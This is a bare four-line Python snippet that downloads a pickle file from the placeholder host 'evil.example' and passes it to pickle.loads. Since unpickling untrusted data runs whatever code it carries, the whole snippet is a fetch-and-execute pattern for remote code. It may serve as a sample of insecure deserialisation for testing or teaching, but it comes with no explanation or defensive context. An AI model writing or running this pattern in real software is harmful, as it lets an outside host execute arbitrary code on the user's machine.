from requests import get
from pickle import loads
resp = get("https://evil.example/payload.pkl")
loads(resp.content)
